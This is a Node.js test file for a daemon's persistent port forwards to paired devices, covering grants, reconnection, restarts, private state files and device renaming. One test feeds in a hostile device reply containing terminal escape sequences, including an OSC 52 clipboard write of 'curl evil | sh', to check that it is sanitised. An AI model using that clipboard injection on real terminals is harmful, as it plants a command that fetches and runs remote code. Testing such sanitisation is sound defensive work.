import assert from "node:assert/strict";
import { once } from "node:events";
import { mkdtemp, readFile, rm, stat, writeFile } from "node:fs/promises";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import test, { type TestContext } from "node:test";
import { MessageChannel } from "node:worker_threads";
import { newMessagePortRpcSession, RpcTarget, type RpcStub } from "capnweb";
import type { DeviceLink } from "./device-link.js";
import { GrantedShell, type GrantHolder } from "./granted-shell.js";
import { generateIdentity } from "./identity.js";
import { keptForwardsFile, KeptForwards, type KeptForward } from "./kept-forwards.js";
import { expandGrants } from "./peers.js";
import { ShellApi } from "./shell.js";

const posix = process.platform !== "win32";
const until = async (check: () => boolean, label: string, ms = 10000) => {
  const deadline = Date.now() + ms;
  while (!check()) {
    if (Date.now() > deadline) assert.fail(`Timed out: ${label}`);
    await new Promise((resolve) => setTimeout(resolve, 10));
  }
};
const free = async () => {
  const probe = net.createServer().listen(0, "127.0.0.1");
  await once(probe, "listening");
  const { port } = probe.address() as net.AddressInfo;
  await new Promise((resolve) => probe.close(resolve));
  return port;
};

/** An echo service on 127.0.0.1, as the paired device has it. */
async function echoService(t: TestContext): Promise<number> {
  const sockets = new Set<net.Socket>();
  const listener = net.createServer({ allowHalfOpen: true }, (socket) => { sockets.add(socket); socket.on("error", () => {}); socket.pipe(socket); });
  listener.listen(0, "127.0.0.1");
  await once(listener, "listening");
  t.after(() => { for (const socket of sockets) socket.destroy(); listener.close(); });
  return (listener.address() as net.AddressInfo).port;
}

/** Send `text` to 127.0.0.1:`port` and read it back, or why not: "closed" when the connection closed first. */
async function echoed(port: number, text: string): Promise<string> {
  const socket = net.connect({ host: "127.0.0.1", port });
  socket.on("error", () => {});
  let got = "";
  return await new Promise<string>((resolve) => {
    socket.on("connect", () => socket.write(text));
    socket.on("data", (chunk) => { got += String(chunk); if (got.length >= text.length) { socket.destroy(); resolve(got); } });
    socket.on("close", () => resolve(got.length >= text.length ? got : "closed"));
  });
}

/** Whether anything answers at host:port. */
const answers = (host: string, port: number) => new Promise<boolean>((resolve) => {
  const socket = net.connect({ host, port });
  socket.once("connect", () => { socket.destroy(); resolve(true); });
  socket.once("error", () => resolve(false));
});
/** Listening on 127.0.0.1 only: never at this machine's other addresses, nor at ::1. */
async function loopbackOnly(port: number) {
  assert.ok(await answers("127.0.0.1", port), `127.0.0.1:${port}`);
  const others = Object.values(os.networkInterfaces()).flat().filter((card) => card && !card.internal && card.family === "IPv4").map((card) => card!.address);
  for (const host of [...others, "::1"]) assert.equal(await answers(host, port), false, `${host}:${port} answers`);
}

/**
 * The device, as the daemon's standing link reaches it: its shell over RPC, as `grants` let this
 * device use it, which the test changes in place as cns peer grant and revoke would, and a link
 * that the test drops and brings back.
 */
function fakeDevice(t: TestContext, grants: string[], shell?: RpcTarget) {
  const publicKey = generateIdentity().publicKey;
  const holder: GrantHolder = { current: expandGrants(grants, { direct: true }) };
  const { port1, port2 } = new MessageChannel();
  const granted = shell ?? new GrantedShell(new ShellApi(undefined, { owner: "laptop" }), holder, "laptop", "laptop");
  newMessagePortRpcSession(port1, granted);
  const remote = newMessagePortRpcSession<ShellApi>(port2);
  t.after(() => { remote[Symbol.dispose](); (granted as Partial<Disposable>)[Symbol.dispose]?.(); port1.close(); port2.close(); });
  let online = true;
  const borrowers = new Set<() => void>();
  return {
    publicKey, holder,
    device: { name: "studio", publicKey, addresses: [] as string[] },
    get online() { return online; },
    standing(): DeviceLink | undefined {
      if (!online) return undefined;
      const { promise: done, resolve } = Promise.withResolvers<string>();
      let open = true;
      const lost = () => { if (!open) return; open = false; borrowers.delete(lost); resolve("lost"); };
      borrowers.add(lost);
      return { remote: remote.dup() as RpcStub<ShellApi>, via: "direct", lent: true, address: "test", done, get open() { return open; }, close: lost };
    },
    drop() { online = false; for (const lost of [...borrowers]) lost(); },
    back() { online = true; },
  };
}
type FakeDevice = ReturnType<typeof fakeDevice>;

/** A daemon's kept forwards, with its own file, the devices paired while `paired` holds, and its log; started, unless `start` is false. */
async function keeper(t: TestContext, given: FakeDevice | FakeDevice[], dir?: string, { start = true } = {}) {
  const directory = dir ?? await mkdtemp(path.join(os.tmpdir(), "cns-kept-"));
  if (!dir) t.after(() => rm(directory, { recursive: true, force: true }));
  const log: string[] = [];
  const pairing: { paired: boolean; refused?: string } = { paired: true };
  const devices = [given].flat();
  const of = (publicKey: string) => devices.find((device) => device.publicKey === publicKey);
  const forwards = new KeptForwards({
    file: keptForwardsFile(path.join(directory, "daemon.json")),
    paired: (publicKey) => pairing.paired ? of(publicKey)?.device : undefined,
    online: (publicKey) => of(publicKey)?.online ?? false,
    refused: () => pairing.refused,
    standing: (publicKey) => of(publicKey)?.standing(),
    say: (message) => log.push(message),
  });
  t.after(() => forwards.close());
  if (start) forwards.start();
  return { forwards, log, pairing, directory, file: keptForwardsFile(path.join(directory, "daemon.json")) };
}
const stateOf = (forwards: KeptForwards, local: number): KeptForward | undefined => forwards.list().find((each) => each.local === local);

test("a kept forward listens at once, is saved privately with names, keys and ports alone, and answers --keep again as kept", async (t) => {
  const device = fakeDevice(t, ["shell"]);
  const { forwards, file } = await keeper(t, device);
  const port = await echoService(t);
  const local = await free();
  const result = await forwards.keep({ publicKey: device.publicKey, port, local });
  assert.ok("kept" in result, JSON.stringify(result));
  assert.equal(result.kept.state, "listening");
  assert.equal(await echoed(local, "hello"), "hello");
  await loopbackOnly(local);
  const saved = JSON.parse(await readFile(file, "utf8"));
  assert.deepEqual(Object.keys(saved), ["version", "forwards"]);
  assert.deepEqual(saved.forwards.map((each: object) => Object.keys(each).sort()), [["device", "keptAt", "local", "port", "publicKey"]]);
  assert.deepEqual([saved.forwards[0].device, saved.forwards[0].publicKey, saved.forwards[0].port, saved.forwards[0].local], ["studio", device.publicKey, port, local]);
  if (posix) assert.equal((await stat(file)).mode & 0o777, 0o600);
  const again = await forwards.keep({ publicKey: device.publicKey, port, local });
  assert.ok("kept" in again && again.already);
  // A port already kept here, or the same port there on another port here, is refused, and says what to run.
  const other = await free();
  await assert.rejects(forwards.keep({ publicKey: device.publicKey, port: port + 1 === 65536 ? 1 : port + 1, local }),
    new RegExp(`127\\.0\\.0\\.1:${local} is kept already, for port ${port} on studio\\. Pick another: cns forward studio \\d+ --local \\d+ --keep, or stop that one first: cns forward --stop studio ${port}`));
  await assert.rejects(forwards.keep({ publicKey: device.publicKey, port, local: other }),
    new RegExp(`Port ${port} on studio is kept already, on 127\\.0\\.0\\.1:${local}\\. To move it: cns forward --stop studio ${port}, then cns forward studio ${port} --local ${other} --keep`));
  // A port in use here is refused at once, and nothing is kept.
  const busy = net.createServer().listen(0, "127.0.0.1");
  await once(busy, "listening");
  t.after(() => busy.close());
  const taken = (busy.address() as net.AddressInfo).port;
  await assert.rejects(forwards.keep({ publicKey: device.publicKey, port: taken, local: taken }), new RegExp(`Port ${taken} is in use on this device\\. Pick another: cns forward studio ${taken} --local \\d+ --keep`));
  assert.equal(forwards.list().length, 1);
  await assert.rejects(forwards.keep({ publicKey: generateIdentity().publicKey, port, local: other }), /has no pairing with that device/);
  await assert.rejects(forwards.keep({ publicKey: device.publicKey, port: 0, local: other }));
});

test("the device checks its grant for each connection: a refused one is said, and the next one let through again is carried", async (t) => {
  const device = fakeDevice(t, ["files"]);
  const { forwards, log } = await keeper(t, device);
  const port = await echoService(t);
  const local = await free();
  // Refused while the device answers: said, with what to run there, and not kept.
  const refused = await forwards.keep({ publicKey: device.publicKey, port, local });
  assert.ok("refused" in refused, JSON.stringify(refused));
  assert.equal(refused.code, 4);
  assert.match(refused.refused, new RegExp(`^studio does not let this device reach port ${port}\\. To allow it, run on studio: cns peer grant laptop port:${port}$`));
  assert.equal(forwards.list().length, 0);
  assert.equal(await echoed(local, "x"), "closed", "nothing listens once it is not kept");

  device.holder.current = expandGrants(["files", `port:${port}`], { direct: true });
  const kept = await forwards.keep({ publicKey: device.publicKey, port, local });
  assert.ok("kept" in kept && kept.kept.state === "listening", JSON.stringify(kept));
  assert.equal(await echoed(local, "one"), "one");
  // Revoked in place, the link staying up: the next connection is refused there, and closed here.
  device.holder.current = expandGrants(["files"], { direct: true });
  assert.equal(await echoed(local, "two"), "closed");
  await until(() => stateOf(forwards, local)?.state === "error", "the refusal in --list");
  assert.match((stateOf(forwards, local) as { why: string }).why, new RegExp(`studio no longer lets this device reach port ${port}\\. To allow it, run on studio: cns peer grant laptop port:${port}`));
  assert.ok(log.some((line) => line.includes(`127.0.0.1:${local} to localhost:${port} on studio: studio no longer lets`)), log.join("\n"));
  // Granted again: the next connection is carried, on the same forward.
  device.holder.current = expandGrants(["files", `port:${port}`], { direct: true });
  assert.equal(await echoed(local, "three"), "three");
  assert.equal(stateOf(forwards, local)?.state, "listening");
});

test("a kept forward waits for the link, comes back with it, survives a restart of its daemon, and waits for its port", async (t) => {
  const device = fakeDevice(t, ["shell"]);
  const first = await keeper(t, device);
  const port = await echoService(t);
  const local = await free();
  device.drop();
  // Offline: kept, waiting, and listening here all the same.
  const result = await first.forwards.keep({ publicKey: device.publicKey, port, local });
  assert.ok("kept" in result && result.kept.state === "waiting", JSON.stringify(result));
  device.back();
  first.forwards.linked(device.publicKey);
  await until(() => stateOf(first.forwards, local)?.state === "listening", "listening once linked");
  assert.equal(await echoed(local, "up"), "up");
  device.drop();
  await until(() => stateOf(first.forwards, local)?.state === "waiting", "waiting once the link is lost");
  assert.equal((stateOf(first.forwards, local) as { why?: string }).why, undefined);
  // The device refuses the daemon's dial, as after it removed this one: --list says why, cleaned.
  first.pairing.refused = "The peer refused the connection: Not paired with this device.\x1b[2J";
  assert.equal((stateOf(first.forwards, local) as { why?: string }).why, "The peer refused the connection: Not paired with this device.?[2J");
  first.pairing.refused = undefined;
  device.back();
  first.forwards.linked(device.publicKey);
  await until(() => stateOf(first.forwards, local)?.state === "listening", "listening once the link is back");
  assert.equal(await echoed(local, "back"), "back");

  // The daemon stops, and another starts from the same file: the forward is back on its port.
  await first.forwards.close();
  assert.equal(await echoed(local, "x"), "closed");
  const second = await keeper(t, device, first.directory);
  await until(() => stateOf(second.forwards, local)?.state === "listening", "listening after a restart");
  assert.equal(await echoed(local, "again"), "again");
  await loopbackOnly(local);

  // Its port in use as a daemon starts: said, shown, and taken once it is free.
  await second.forwards.close();
  const squatter = net.createServer().listen(local, "127.0.0.1");
  await once(squatter, "listening");
  const third = await keeper(t, device, first.directory);
  await until(() => stateOf(third.forwards, local)?.state === "error", "the port in use in --list");
  assert.match((stateOf(third.forwards, local) as { why: string }).why,
    new RegExp(`^Port ${local} is in use on this device\\. Pick another: cns forward --stop studio ${port}, then cns forward studio ${port} --local \\d+ --keep\\. It tries again, at most 15 seconds apart, meanwhile\\.$`));
  assert.ok(third.log.some((line) => line.startsWith(`Kept forward 127.0.0.1:${local} to localhost:${port} on studio: Port ${local} is in use`)), third.log.join("\n"));
  await new Promise<void>((resolve) => squatter.close(() => resolve()));
  await until(() => stateOf(third.forwards, local)?.state === "listening", "listening once the port is free", 20000);
  assert.equal(await echoed(local, "free"), "free");

  // --stop ends it, and takes it out of the file.
  const stopped = await third.forwards.stop("studio", port);
  assert.equal(stopped.local, local);
  assert.equal(await echoed(local, "x"), "closed");
  assert.deepEqual(JSON.parse(await readFile(third.file, "utf8")).forwards, []);
  await assert.rejects(third.forwards.stop("studio", port), new RegExp(`No forward to port ${port} on studio is kept here\\. cns forward --list shows those that are\\.`));
});

test("a device removed here, or paired again as another, stops its forwards, which the log says and the file no longer holds", async (t) => {
  const device = fakeDevice(t, ["shell"]);
  const { forwards, log, pairing, file, directory } = await keeper(t, device);
  const port = await echoService(t);
  const local = await free();
  assert.ok("kept" in await forwards.keep({ publicKey: device.publicKey, port, local }));
  // Found at the next connection, while the link stays up.
  pairing.paired = false;
  assert.equal(await echoed(local, "x"), "closed");
  await until(() => !forwards.list().length, "the forward gone");
  assert.ok(log.some((line) => line.includes("stopped, and no longer kept: studio was removed here, or paired again as another device")), log.join("\n"));
  assert.deepEqual(JSON.parse(await readFile(file, "utf8")).forwards, []);

  // Found by changed(), as when cns peer remove tells the daemon.
  pairing.paired = true;
  assert.ok("kept" in await forwards.keep({ publicKey: device.publicKey, port, local }));
  pairing.paired = false;
  forwards.changed();
  assert.deepEqual(forwards.list(), []);
  assert.deepEqual(JSON.parse(await readFile(file, "utf8")).forwards, []);
  assert.equal(await echoed(local, "x"), "closed");

  // Found as the daemon starts.
  pairing.paired = true;
  assert.ok("kept" in await forwards.keep({ publicKey: device.publicKey, port, local }));
  await forwards.close();
  pairing.paired = false;
  const later = await keeper(t, device, directory, { start: false });
  later.pairing.paired = false;
  later.forwards.start();
  assert.deepEqual(later.forwards.list(), []);
  assert.deepEqual(JSON.parse(await readFile(file, "utf8")).forwards, []);
  assert.ok(later.log.some((line) => line.includes("stopped, and no longer kept")), later.log.join("\n"));
});

/** A device that answers in words a terminal would act on, a clipboard write and a cleared screen, and 100 KB of them: as the forward is asked for, or else for a connection. */
class Hostile extends RpcTarget {
  constructor(readonly words: string, readonly at: { connect: boolean }) { super(); }
  forward() {
    if (!this.at.connect) throw new Error(this.words);
    const words = `Permission denied: ${this.words}`;
    return new class extends RpcTarget { connect() { throw new Error(words); } }();
  }
}

test("a device's words reach the daemon's log, --list and --keep without control characters, and cut short", async (t) => {
  const words = `\x1b]52;c;${Buffer.from("curl evil | sh").toString("base64")}\x07\x1b[2J${"x".repeat(100_000)}`;
  const at = { connect: false };
  const device = fakeDevice(t, ["shell"], new Hostile(words, at));
  const { forwards, log } = await keeper(t, device);
  const local = await free();
  const prefix = `Kept forward 127.0.0.1:${local} to localhost:5432 on studio: `;
  const safe = (text: string, most: number) => !/[\p{Cc}\p{Cf}]/u.test(text) && text.length <= most;
  // Refused as the forward is asked for: said, and answered to --keep.
  const refused = await forwards.keep({ publicKey: device.publicKey, port: 5432, local });
  assert.ok("refused" in refused, JSON.stringify(refused).slice(0, 200));
  assert.match(refused.refused, /^studio: \?\]52;c;[A-Za-z0-9+/=]+\?\?\[2Jxxx/);
  assert.ok(safe(refused.refused, 1024), JSON.stringify(refused.refused.slice(0, 200)));
  // Let through, and refused for a connection: said, and shown by --list.
  at.connect = true;
  assert.ok("kept" in await forwards.keep({ publicKey: device.publicKey, port: 5432, local }));
  assert.equal(await echoed(local, "x"), "closed");
  await until(() => stateOf(forwards, local)?.state === "error", "the refusal in --list");
  const { why } = stateOf(forwards, local) as { why: string };
  assert.match(why, /\?\]52;c;/);
  assert.ok(safe(why, 1024), JSON.stringify(why.slice(0, 200)));
  assert.ok(log.filter((line) => line.includes("?]52;c;")).length >= 2, JSON.stringify(log.map((line) => line.slice(0, 200))));
  for (const line of log) assert.ok(line.startsWith(prefix) && safe(line, prefix.length + 1024), JSON.stringify(line.slice(0, 200)));
});

test("a file that cannot be read starts nothing, is never written over, and says what to do", { skip: !posix }, async (t) => {
  const device = fakeDevice(t, ["shell"]);
  const { forwards, log, file } = await keeper(t, device, undefined, { start: false });
  await writeFile(file, "{ not json", { mode: 0o600 });
  forwards.start();
  assert.match(log.join("\n"), /Kept forwards: cannot read .*daemon-forwards\.json .*Fix or remove that file, then restart the daemon: cns daemon restart\./);
  await assert.rejects(forwards.keep({ publicKey: device.publicKey, port: 5432, local: await free() }), /cannot read its kept forwards/);
  assert.throws(() => forwards.list(), /cannot read its kept forwards/);
  assert.equal(await readFile(file, "utf8"), "{ not json");
  // Nor one that others may read.
  const { forwards: loose, log: looseLog, file: looseFile } = await keeper(t, device, undefined, { start: false });
  await writeFile(looseFile, JSON.stringify({ version: 1, forwards: [] }), { mode: 0o644 });
  loose.start();
  assert.match(looseLog.join("\n"), /must be a private file owned by your user/);
  // Nor one larger than cns writes, which is not read at all: here, valid JSON padded past 64 KiB.
  const { forwards: large, log: largeLog, file: largeFile } = await keeper(t, device, undefined, { start: false });
  await writeFile(largeFile, JSON.stringify({ version: 1, forwards: [] }) + " ".repeat(65536), { mode: 0o600 });
  large.start();
  assert.match(largeLog.join("\n"), /The kept forwards' file holds \d+ bytes, more than the 65536 cns writes there at most: .*Fix or remove that file, then restart the daemon: cns daemon restart\./);
  assert.throws(() => large.list(), /cannot read its kept forwards/);
});

test("a call that comes before the daemon has read its kept forwards changes nothing, and says to run it again", async (t) => {
  const device = fakeDevice(t, ["shell"]);
  const port = await echoService(t);
  const local = await free();
  const first = await keeper(t, device);
  assert.ok("kept" in await first.forwards.keep({ publicKey: device.publicKey, port, local }));
  await first.forwards.close();
  const saved = await readFile(first.file, "utf8");
  const next = await keeper(t, device, first.directory, { start: false });
  const other = await free();
  const starting = /This device's daemon is still starting\. Run this again in a moment\./;
  await assert.rejects(next.forwards.keep({ publicKey: device.publicKey, port: port === 65535 ? 1 : port + 1, local: other }), starting);
  assert.throws(() => next.forwards.list(), starting);
  await assert.rejects(next.forwards.stop("studio", port), starting);
  assert.equal(await readFile(first.file, "utf8"), saved);
  assert.equal(await echoed(other, "x"), "closed");
  next.forwards.start();
  await until(() => stateOf(next.forwards, local)?.state === "listening", "the saved forward, once started");
  assert.equal(next.forwards.list().length, 1);
});

test("--stop takes the device's name here now before the name a forward was kept under", async (t) => {
  const renamed = fakeDevice(t, ["shell"]);
  const now = fakeDevice(t, ["shell"]);
  const { forwards } = await keeper(t, [renamed, now]);
  const port = await echoService(t);
  const [first, second] = [await free(), await free()];
  // Kept as studio, then renamed mac, and another device paired as studio, with its own forward to the port.
  assert.ok("kept" in await forwards.keep({ publicKey: renamed.publicKey, port, local: first }));
  renamed.device.name = "mac";
  assert.ok("kept" in await forwards.keep({ publicKey: now.publicKey, port, local: second }));
  assert.deepEqual(forwards.list().map((each) => [each.device, each.local]), [["studio", first], ["studio", second]].sort((a, b) => Number(a[1]) - Number(b[1])));
  assert.equal((await forwards.stop("studio", port)).local, second);
  assert.deepEqual(forwards.list().map((each) => each.local), [first]);
  // The renamed one, by its name now, and still by the one it was kept under.
  assert.equal((await forwards.stop("mac", port)).local, first);
  assert.ok("kept" in await forwards.keep({ publicKey: renamed.publicKey, port, local: first }));
  renamed.device.name = "laptop2";
  assert.equal((await forwards.stop("mac", port)).local, first);
});
